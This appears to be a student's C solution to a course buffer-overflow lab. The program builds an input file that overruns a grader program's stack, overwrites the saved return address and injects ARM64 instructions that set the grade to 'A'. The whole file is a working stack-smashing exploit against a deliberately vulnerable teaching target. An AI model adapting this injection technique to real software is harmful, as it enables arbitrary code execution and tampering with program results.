/*--------------------------------------------------------------------*/
/* createdataA.c                                                      */
/* Author: Zashaan Shaik                                              */
/*--------------------------------------------------------------------*/

/* Produces a file called dataA with the student name, a nullbyte, 
padding to overrun the stack, and a set of machine code that assigns the
grade A and skips down to the print. this is done starting by the 
overwrite of getName's stored x30, pointing to the new machine language
to be excecuted */
#include "miniassembler.h"
#include <stdio.h>
#include <stdlib.h>

/* main method that takes in no command-line arguements and reads in no
inputs. it creates the file dataA that contains the name to be fed into
the grader program. it also writes to stderr in the case where the file 
is not created successfully. in either case nothing is written to 
stdout. will return EXIT_SUCCESS if success and EXIT_FAILURE when it 
fails */
int main(void) {
    /* variable for the file */
    FILE *pCreatedFile;

    /* variables to store important addresses */
    unsigned long ulNameAddy;
    unsigned long ulGradeAddy;
    unsigned long ulPrintAddy;
    
    /* variable to store the actual instruction */
    unsigned int uiIntsr;

    /* creates the initial file */
    pCreatedFile = fopen("dataA", "wb");

    /* stores the correct address in the variables */
    ulNameAddy = 0x420058UL;
    ulGradeAddy = 0x420044UL;
    ulPrintAddy = 0x40089cUL;

    /* checks if the file has been created properly */
    if (pCreatedFile == NULL) {
        fprintf(stderr, "dataA file not created properly initially");
        return EXIT_FAILURE;
    }

/*--------------------------------------------------------------------*/
    /* writes the name into the dataA file. returns
    EXIT_FAILURE if not done properly 22 bytes printed */ 
    if(fputs("Zashaan Tahaqqum Shaik", pCreatedFile) == -1) {
        fprintf(stderr, "dataA file not populated properly");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* writes the string end char into the dataA file. returns
    EXIT_FAILURE if not done properly 23 bytes printed so far */
    if(fputc('\0', pCreatedFile) == -1) {
        fprintf(stderr, "dataA file string end char add failed");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* writes one padding char into the dataA file. returns
    EXIT_FAILURE if not done properly 24 bytes printed so far */
    if(fputc('z', pCreatedFile) == -1) {
        fprintf(stderr, "dataA post name 1st padding failed");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* need to update the value of ulNameAddy now since this is added */
    ulNameAddy += 24;

/*--------------------------------------------------------------------*/
    /* this part is the part that adds the machine code */
    /* adr x0, grade */
    uiIntsr = MiniAssembler_adr(0, ulGradeAddy, ulNameAddy);
    /* checks that it has been written properly */
    if(fwrite(&uiIntsr, sizeof(uiIntsr), 1, pCreatedFile) != 1) {
        fprintf(stderr, "error in adr write to file");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }
    
    /* mov w1, #'A' */
    uiIntsr = MiniAssembler_mov(1, 'A');
    /* checks that it has been written properly */
    if(fwrite(&uiIntsr, sizeof(uiIntsr), 1, pCreatedFile) != 1) {
        fprintf(stderr, "error in mov write to file");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* strb w1, [x0] */
    uiIntsr = MiniAssembler_strb(1, 0);
    /* checks that it has been written properly */
    if(fwrite(&uiIntsr, sizeof(uiIntsr), 1, pCreatedFile) != 1) {
        fprintf(stderr, "error in strb write to file");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* b printf("%c is your grade.\n", grade); */
    uiIntsr = MiniAssembler_b(ulPrintAddy, ulNameAddy + 12);
    /* checks that it has been written properly */
    if(fwrite(&uiIntsr, sizeof(uiIntsr), 1, pCreatedFile) != 1) {
        fprintf(stderr, "error in a write to file");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

/*--------------------------------------------------------------------*/

    /* writes the extra bytes into the dataA file. returns
    EXIT_FAILURE if not done properly 48 characters printed total */
    if(fputs("steph cur", pCreatedFile) == -1) {
        fprintf(stderr, "dataA file padding add failed");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

/*--------------------------------------------------------------------*/

    /* adds the address that should be fed into the x30 position */
    if(fwrite(&ulNameAddy, sizeof(ulNameAddy), 1, pCreatedFile) != 1) {
        fprintf(stderr, "population of the target address failed");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* closes the file now and printes and error if not done properly */
    if(fclose(pCreatedFile) == -1) {
        fprintf(stderr, "dataA file not closed properly");
        return EXIT_FAILURE;
    }

    /* if got here then file has been created successfully */
    return EXIT_SUCCESS;
}